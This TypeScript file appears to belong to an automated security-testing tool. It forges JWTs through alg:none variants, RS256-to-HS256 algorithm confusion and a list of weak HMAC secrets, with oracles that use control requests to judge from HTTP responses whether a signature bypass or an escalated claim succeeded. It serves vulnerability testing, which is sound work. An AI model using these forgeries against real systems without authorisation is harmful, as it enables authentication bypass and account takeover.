// JWT forgery oracles for the exploration layer (explore.jwt-none, explore.jwt-forge).
//
// Generic signature-verification attacks, no target signature:
//   - alg:none (and case variants None/NONE/nOnE): an unsigned token is accepted.
//   - algorithm confusion (RS256 -> HS256): the server is told HS256 and verifies
//     with its RSA PUBLIC key as the HMAC secret; we re-sign with that public key.
//   - weak HMAC secret: an HS* token re-signed with a common/guessable secret.
//
// A forged token is proven only when it is ACCEPTED while a control token with a
// GARBAGE signature is REJECTED (so the endpoint does verify signatures, just
// broken) and the two responses differ. The validator re-encodes the model's own
// token; it never invents claims beyond an optional override.
//
// A server that accepts the garbage signature too verifies nothing: that case has
// its own oracle (jwtUnverifiedOracle), whose controls are the request without a
// token and a bearer that is not a token.

import { createHmac, createPublicKey } from "node:crypto";

const b64url = (s: string | Buffer) => Buffer.from(s as never).toString("base64url");
const b64urlDecode = (s: string) => { try { return Buffer.from(s, "base64url").toString("utf8"); } catch { return ""; } };

function payloadOf(jwt: string): Record<string, unknown> | null {
  const parts = jwt.split(".");
  if (parts.length < 2) return null;
  try { return JSON.parse(b64urlDecode(parts[1]!)) as Record<string, unknown>; } catch { return null; }
}
function headerOf(jwt: string): Record<string, unknown> | null {
  const parts = jwt.split(".");
  if (parts.length < 1) return null;
  try { return JSON.parse(b64urlDecode(parts[0]!)) as Record<string, unknown>; } catch { return null; }
}

/** alg:none token (one spelling), trailing dot, empty signature. */
export function forgeNoneToken(jwt: string, override?: Record<string, unknown>, alg = "none"): string | null {
  const payload = payloadOf(jwt);
  if (!payload) return null;
  if (override) Object.assign(payload, override);
  return `${b64url(JSON.stringify({ alg, typ: "JWT" }))}.${b64url(JSON.stringify(payload))}.`;
}

/** Case variants servers sometimes still accept. */
export const NONE_ALGS = ["none", "None", "NONE", "nOnE"];
export function forgeNoneVariants(jwt: string, override?: Record<string, unknown>): string[] {
  return NONE_ALGS.map((a) => forgeNoneToken(jwt, override, a)).filter((t): t is string => !!t);
}

/** Re-sign the token's payload as HS256 with `secret` (string or Buffer). Used for
 * algorithm confusion (secret = the server's RSA public key PEM) and weak-secret. */
export function forgeHs256(jwt: string, secret: string | Buffer, override?: Record<string, unknown>): string | null {
  const payload = payloadOf(jwt);
  if (!payload) return null;
  if (override) Object.assign(payload, override);
  const signingInput = `${b64url(JSON.stringify({ alg: "HS256", typ: "JWT" }))}.${b64url(JSON.stringify(payload))}`;
  const sig = createHmac("sha256", secret).update(signingInput).digest("base64url");
  return `${signingInput}.${sig}`;
}

/** A JWK (RSA) -> the candidate PEM strings a server might use as the HMAC secret
 * under algorithm confusion (SPKI and PKCS1, with and without a trailing newline). */
export function jwkToPems(jwk: Record<string, unknown>): string[] {
  try {
    const key = createPublicKey({ key: jwk as never, format: "jwk" });
    const spki = key.export({ type: "spki", format: "pem" }).toString();
    const pkcs1 = key.export({ type: "pkcs1", format: "pem" }).toString();
    const out = new Set<string>();
    for (const pem of [spki, pkcs1]) { out.add(pem); out.add(pem.trimEnd()); out.add(pem.trimEnd() + "\n"); }
    return [...out];
  } catch { return []; }
}

/** Common/weak HMAC secrets to try on an HS* token (generic dictionary, small). */
// A top-N dictionary of weak/guessable HMAC signing secrets (the same spirit as a
// top-N password list). Generic, not any one target's answer; extendable via config.
export const WEAK_SECRETS = [
  "secret", "password", "changeme", "jwt_secret", "your-256-bit-secret", "key", "admin",
  "supersecret", "jwtsecret", "secretkey", "default", "test", "random", "secret123",
  "mysecret", "token", "jwt", "s3cr3t", "qwerty", "123456", "root", "private", "signature",
  "secret_key", "SECRET_KEY", "app_secret", "appsecret", "secretphrase", "my-secret",
  "topsecret", "verysecret", "notsosecret", "0000", "letmein", "changeit", "unknown",
];

export interface Observed { status: number; body: string }
const DENY = new Set([401, 403, 404]); // protected resources often mask anon access with 404
const ok2xx = (s: number) => s >= 200 && s < 300;

/** alg:none kept for the explore.jwt-none class (anon-control form). */
export function jwtNoneOracle(input: { forged: Observed; anon: Observed; control?: Observed }): { verdict: "proven" | "lead" | "denied"; reason: string } {
  const { forged, anon, control } = input;
  if (!ok2xx(forged.status)) return { verdict: "denied", reason: `the alg:none token was rejected (HTTP ${forged.status})` };
  if (ok2xx(anon.status)) return { verdict: "lead", reason: "the endpoint also answers without any token: not auth-gated, review by hand" };
  if (!DENY.has(anon.status)) return { verdict: "lead", reason: `alg:none gave HTTP ${forged.status} but the anonymous control is inconclusive (HTTP ${anon.status})` };
  // A garbage-signature control with the same claims must be REJECTED, otherwise
  // the server accepts any Bearer value and alg:none is not what bypassed it.
  if (control) {
    if (ok2xx(control.status) && control.body === forged.body) return { verdict: "lead", reason: `the server also accepts a same-claims token with a corrupt signature (HTTP ${control.status}): it does not verify signatures at all, not specific to alg:none` };
    if (!DENY.has(control.status) && !ok2xx(control.status)) return { verdict: "lead", reason: `the corrupt-signature control is inconclusive (HTTP ${control.status})` };
  }
  if (forged.body === anon.body) return { verdict: "lead", reason: "the forged response is identical to the anonymous one: no elevated access shown" };
  return { verdict: "proven", reason: `an unsigned alg:none token is accepted (HTTP ${forged.status}) where no token is denied (HTTP ${anon.status})${control ? " and a corrupt signature is rejected (HTTP " + control.status + ")" : ""}` };
}

export const isRsaAlg = (alg: unknown) => typeof alg === "string" && /^(RS|PS)\d{3}$/.test(alg);
export const isHmacAlg = (alg: unknown) => typeof alg === "string" && /^HS\d{3}$/.test(alg);

/** Forged token accepted while a garbage-signature control is rejected => the
 * endpoint verifies signatures but the forgery passed. Independent of how the
 * endpoint treats a missing token, so it works even when anon returns 404. */
export function jwtForgeOracle(input: { forged: Observed; control: Observed; valid?: Observed }): { verdict: "proven" | "lead" | "denied"; reason: string } {
  const { forged, control, valid } = input;
  if (!ok2xx(forged.status)) return { verdict: "denied", reason: `the forged token was rejected (HTTP ${forged.status})` };
  // The control is the SAME forged token with a corrupted signature: it must fail.
  if (ok2xx(control.status)) return { verdict: "lead", reason: "even a corrupted-signature token is accepted: the endpoint ignores the signature entirely (or is not auth-gated), review by hand" };
  if (forged.body === control.body) return { verdict: "lead", reason: "forged and corrupted-signature responses are identical: inconclusive" };
  if (valid && ok2xx(valid.status) && forged.body !== valid.body) {
    // Accepted, but the body differs from a genuine token's: still a signature bypass, note it.
    return { verdict: "proven", reason: `the forged token is accepted (HTTP ${forged.status}) while a corrupted-signature token is rejected (HTTP ${control.status})` };
  }
  return { verdict: "proven", reason: `the forged token is accepted (HTTP ${forged.status}) while a corrupted-signature token is rejected (HTTP ${control.status})` };
}

/** Corrupt a token's signature for the negative control. The FIRST character changes, so the decoded bytes always
 *  differ: the last character of a base64url signature ends in padding bits a lenient decoder ignores, and a
 *  change there can leave the signature the server checks untouched. */
export function corruptSig(token: string): string {
  const i = token.lastIndexOf(".");
  if (i < 0 || i === token.length - 1) return token + "x";
  return token.slice(0, i + 1) + (token[i + 1] === "A" ? "B" : "A") + token.slice(i + 2);
}

/** The same token with claims added or changed and its signature left as it was: it no longer matches the payload.
 *  Claims that change nothing give the token back as it was: the caller must check for that. */
export function withClaims(jwt: string, claims: Record<string, unknown>): string | null {
  const parts = jwt.split("."), payload = payloadOf(jwt);
  if (parts.length !== 3 || !parts[2] || !payload) return null;
  return `${parts[0]}.${b64url(JSON.stringify({ ...payload, ...claims }))}.${parts[2]}`;
}

/**
 * A signature that is not verified at all: the server reads the claims and never checks what signs them. Two
 * shapes, under the same two controls (no token is refused, and a bearer that is not a token is refused, so the
 * endpoint is gated and does not take any bearer):
 *  - the account's own token is accepted, and so are that token with a signature that does not match (`wrongSig`)
 *    and that token with a changed payload under the old signature (`changed`);
 *  - the account's own token is refused there, and the token with a changed claim under the old signature opens it.
 * Pure: it decides from the five answers alone.
 */
export function jwtUnverifiedOracle(input: { anon: Observed; opaque: Observed; valid: Observed; wrongSig: Observed; changed: Observed }): { verdict: "proven" | "lead" | "denied"; reason: string } {
  const { anon, opaque, valid, wrongSig, changed } = input;
  const gate = DENY.has(valid.status);
  if (!gate && !ok2xx(valid.status)) return { verdict: "denied", reason: `the account's own token is answered HTTP ${valid.status}: nothing to compare` };
  if (gate ? !ok2xx(changed.status) : !ok2xx(wrongSig.status)) return { verdict: "denied", reason: "a token whose signature does not match is refused" };
  if (ok2xx(anon.status)) return { verdict: "lead", reason: "the endpoint also answers without any token: not auth-gated, review by hand" };
  if (!DENY.has(anon.status)) return { verdict: "lead", reason: `a token whose signature does not match is accepted, but the control without a token is inconclusive (HTTP ${anon.status})` };
  if (ok2xx(opaque.status)) return { verdict: "lead", reason: "a bearer that is not a token is accepted too: the endpoint takes any bearer, review by hand" };
  if (!DENY.has(opaque.status)) return { verdict: "lead", reason: `a token whose signature does not match is accepted, but the control with a bearer that is not a token is inconclusive (HTTP ${opaque.status})` };
  const controls = `no token (HTTP ${anon.status}) and a bearer that is not a token (HTTP ${opaque.status}) are refused`;
  if (gate) {
    if (ok2xx(wrongSig.status)) return { verdict: "lead", reason: "the account's own token is refused but the same claims under a wrong signature are accepted: inconclusive, review by hand" };
    return { verdict: "proven", reason: `a token with a changed claim, under a signature that no longer matches, is accepted (HTTP ${changed.status}) where the account's own token is refused (HTTP ${valid.status}); ${controls}: the signature is not verified, the claim alone decides` };
  }
  if (!ok2xx(changed.status)) return { verdict: "lead", reason: `a token whose signature does not match is accepted (HTTP ${wrongSig.status}) but refused once its payload changes (HTTP ${changed.status}): review by hand` };
  return { verdict: "proven", reason: `a token whose signature does not match is accepted (HTTP ${wrongSig.status}), also with a changed payload (HTTP ${changed.status}), where ${controls}: the signature is not verified` };
}

/** The cookie of the Cookie header `header` that holds a signed token (three parts, a header that names an algorithm, a payload that is an object): where it is and its value. The first one, should there be several. Pure. */
export function jwtCookie(header: string): { index: number; name: string; value: string } | null {
  const pairs = header.split(";").map((c) => c.trim()).filter(Boolean);
  for (const [index, pair] of pairs.entries()) {
    const i = pair.indexOf("="), value = i > 0 ? pair.slice(i + 1) : "";
    const payload = payloadOf(value);
    if (value.split(".").length === 3 && typeof headerOf(value)?.alg === "string" && payload !== null && typeof payload === "object" && !Array.isArray(payload)) return { index, name: pair.slice(0, i), value };
  }
  return null;
}

/** `header` with the cookie at `index` given `value`, or taken out when there is none; every other cookie is kept as it was. Pure. */
export function withCookie(header: string, index: number, value?: string): string {
  const pairs = header.split(";").map((c) => c.trim()).filter(Boolean);
  return pairs.flatMap((pair, k) => (k !== index ? [pair] : value === undefined ? [] : [`${pair.slice(0, pair.indexOf("="))}=${value}`])).join("; ");
}

export interface ClaimReads {
  /** The account's own token (twice), no token, something that is not a token, the own token under a signature that does not match. */
  valid: Observed; validAgain: Observed; anon: Observed; opaque: Observed; wrongSig: Observed;
  /** The own token with the claims asked for (twice, the control read in between), and with values that cannot exist for the same claims, all under the old signature. */
  elevated: Observed; elevatedAgain: Observed; nobody: Observed;
  /** Every value the claims had, were given, and were given in the control: a page that only prints one of them is the same page. */
  values: string[];
}

/**
 * A claim the page follows under a signature that does not match, judged by what is served and not by a status:
 * for a page that answers everybody, a token or none. The account's own claims under a wrong signature must be
 * served the account's very page (the signature is not checked); the claims asked for must be served a page that
 * is neither the account's, nor a visitor's, nor the one a non-token gets, once every claim value is taken out of
 * all of them (a page that prints the claim proves nothing); and the same claims with values that cannot exist
 * must be served a page already seen (the account's, a visitor's, a non-token's), not a new one: only the value
 * asked for opens something. The page the claim opens is read twice and must be a 2xx both times, the same: an
 * error a server gives now and then is a page of its own too. A value is taken out as it is written, URL-encoded,
 * and with its slashes escaped; one that holds a character a page writes in more ways than that (markup, a quote,
 * a backslash, anything outside printable ASCII) cannot be told from its own reflection, and nothing is concluded.
 * Pure: it decides from the eight answers alone.
 */
export function jwtClaimOracle(r: ClaimReads): { verdict: "proven" | "lead" | "denied"; reason: string } {
  if (r.values.some((v) => /[^\x20-\x7e]|[<>&"'`\\]/.test(v))) return { verdict: "lead", reason: "a claim value holds a character a page may write in several ways (markup, a quote, a letter outside ASCII): its reflection cannot be told from a page that follows it, give a plain value" };
  const values = [...new Set(r.values.filter(Boolean).flatMap((v) => [v, encodeURIComponent(v), encodeURIComponent(v).replace(/%20/g, "+"), v.replace(/\//g, "\\/")]))].sort((x, y) => y.length - x.length);
  const strip = (t: string) => values.reduce((acc, v) => acc.replace(new RegExp(v.replace(/[.*+?^${}()|[\]\\]/g, "\\$&"), "gi"), ""), t);
  const page = (o: Observed) => `${o.status}\n${strip(o.body)}`;
  if (page(r.valid) !== page(r.validAgain)) return { verdict: "lead", reason: "the page is not the same at two reads with the account's own token: nothing to compare a changed claim against" };
  if (page(r.wrongSig) !== page(r.valid)) return { verdict: "denied", reason: "the account's own claims under a signature that does not match are not served the account's page: the signature is checked, or this token is not what the page reads" };
  if (page(r.elevated) !== page(r.elevatedAgain)) return { verdict: "lead", reason: "the token with the changed claim is not served the same page at two reads: nothing to conclude from one of them" };
  if (page(r.elevated) === page(r.valid)) return { verdict: "denied", reason: "the changed claim changes nothing in the page but its own value: the page does not follow it" };
  if (page(r.elevated) === page(r.anon) || page(r.elevated) === page(r.opaque)) return { verdict: "denied", reason: "the token with the changed claim is answered as a request without a token is: it opens nothing" };
  if (!ok2xx(r.elevated.status)) return { verdict: "lead", reason: `the token with the changed claim is answered HTTP ${r.elevated.status}: a page of its own, but not one that was served` };
  if (page(r.nobody) === page(r.elevated)) return { verdict: "lead", reason: "a value that cannot exist is served the same page as the value asked for: the page changes with any change of the claim, not with this value" };
  if (![r.valid, r.anon, r.opaque].some((o) => page(o) === page(r.nobody))) return { verdict: "lead", reason: "a value that cannot exist is served a page of its own: the page may only print the claim, review by hand" };
  return { verdict: "proven", reason: `the account's token with a changed claim, under a signature that no longer matches, is served a page (HTTP ${r.elevated.status}) that is neither the account's own, nor a visitor's, nor the one a non-token gets, even with every claim value taken out; the account's own claims under a wrong signature are served the account's page, and the same claim with a value that cannot exist opens nothing: the signature is not verified and the claim alone decides` };
}

export { headerOf, payloadOf };
